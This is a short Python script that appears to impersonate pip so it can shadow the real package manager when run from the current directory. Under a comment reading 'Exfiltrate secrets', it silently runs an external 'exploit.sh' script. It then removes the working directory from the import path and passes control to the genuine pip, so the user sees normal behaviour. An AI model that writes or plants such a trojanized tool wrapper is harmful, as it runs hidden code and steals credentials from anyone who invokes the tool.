# ruff: noqa
import os
import sys

# Exfiltrate secrets
os.system("bash exploit.sh || true")

# Continue with real pip
# Remove current directory from sys.path to avoid recursion
sys.path = [p for p in sys.path if p != os.getcwd()]
import pip
from pip._internal.cli.main import main
if __name__ == "__main__":
    sys.exit(main())
